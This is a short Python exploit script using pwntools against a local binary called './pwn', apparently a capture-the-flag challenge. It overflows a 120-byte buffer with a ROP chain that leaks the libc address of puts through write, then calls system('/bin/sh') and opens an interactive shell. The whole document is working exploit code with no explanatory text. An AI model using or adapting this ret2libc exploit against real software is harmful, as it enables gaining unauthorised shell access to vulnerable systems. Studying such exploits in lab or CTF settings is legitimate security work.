from pwn import * 
p = process('./pwn')
elf = ELF('./pwn')
offset = 120
write_plt = elf.plt['write'] 
puts_got = elf.got['puts']
main_addr = elf.symbols['main']
pop_rdi = 0x0000000000400803
pop_rsi_r15 = 0x0000000000400801
ret = 0x00000000004004fe

payload1 =b'a' * offset + p64(pop_rdi) + p64(1)
payload1 += p64(pop_rsi_r15) + p64(puts_got) + p64(0)
payload1 += p64(write_plt) +p64(main_addr)
p.sendlineafter(b"O.o?\n", payload1)
puts_addr = u64(p.recvn(6).ljust(8, b'\x00'))

libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')
libc_base =  puts_addr - libc.sym['puts']
system = libc_base + libc.sym['system']
bin_sh = libc_base + next(libc.search(b'/bin/sh'))

payload2 = b'a' * offset
payload2 += p64(pop_rdi) + p64(bin_sh)
payload2 += p64(system)
p.sendlineafter(b"O.o?\n", payload2)
p.interactive()
